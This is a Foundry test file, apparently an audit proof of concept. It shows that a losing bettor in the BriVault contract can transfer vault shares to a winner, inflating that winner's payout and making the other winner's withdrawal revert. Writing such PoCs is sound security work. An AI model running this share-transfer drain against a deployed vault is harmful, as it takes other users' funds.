// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;
import {Test, console} from "forge-std/Test.sol";
import {BriVault} from "../src/briVault.sol";
import {IERC20} from "@openzeppelin/contracts/token/ERC20/IERC20.sol";
import {MockERC20} from "./MockErc20.t.sol";
contract Poc7 is Test {
    function test_R14_transfer_shares_drains_other_winner() public {
        address alice = makeAddr("alice"); address bob = makeAddr("bob"); address charlie = makeAddr("charlie");
        address owner = makeAddr("owner");
        MockERC20 t = new MockERC20("M","M");
        address[3] memory us = [alice,bob,charlie];
        uint256 start = block.timestamp + 2 days; uint256 end_ = start + 31 days;
        vm.prank(owner);
        BriVault v = new BriVault(IERC20(address(t)), 150, start, makeAddr("fee"), 0.0002 ether, end_);
        string[48] memory c; for (uint i; i<48; i++) c[i] = vm.toString(i);
        vm.prank(owner); v.setCountry(c);
        for (uint i; i<3; i++) { t.mint(us[i], 100 ether); vm.startPrank(us[i]); t.approve(address(v), type(uint256).max); v.deposit(10 ether, us[i]); vm.stopPrank(); }
        vm.prank(alice); v.joinEvent(0); vm.prank(bob); v.joinEvent(0); vm.prank(charlie); v.joinEvent(1);
        vm.warp(end_+1); vm.prank(owner); v.setWinner(0);
        uint256 sh = v.balanceOf(charlie);
        vm.prank(charlie); v.transfer(alice, sh);
        uint256 a0 = t.balanceOf(alice);
        vm.prank(alice); v.withdraw();
        console.log("alice payout:", t.balanceOf(alice)-a0, " vault total was 29.55e18");
        vm.prank(bob); vm.expectRevert(); v.withdraw();
        console.log("bob reverted; vault left:", t.balanceOf(address(v)));
    }
}
